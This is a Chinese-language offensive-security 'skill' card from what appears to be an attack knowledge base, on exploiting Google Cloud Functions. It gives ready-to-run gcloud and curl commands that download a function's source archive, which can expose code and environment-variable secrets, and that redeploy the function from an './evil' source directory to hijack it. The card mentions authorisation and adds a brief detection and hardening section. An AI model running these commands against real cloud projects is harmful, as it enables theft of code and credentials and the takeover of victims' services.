---
title: "GCP：Cloud Functions 代码面（利用）"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "gcp,cloud,functions,代码面,利用,next-gen,gcp-cloud-functions-attack,md,｜云安全·攻击利用阶段｜环境变量密钥+源码包下载,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/gcp-cloud-functions-attack.md"
---

# GCP：Cloud Functions 代码面（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：环境变量密钥+源码包下载 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
curl -sL "https://storage.googleapis.com/generated-codearchives/$(gcloud functions describe f --format='value(sourceArchiveUrl)')" -o f.zip  # 源码拉取
gcloud functions deploy f --runtime python311 --trigger-http --entry-point x --source ./evil  # 劫持部署(高危授权)
# 公开触发：curl https://REGION-PROJ.cloudfunctions.net/f
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：gcp
- 用 skill_search 检索：cloud-functions
- 用 skill_search 检索：利用
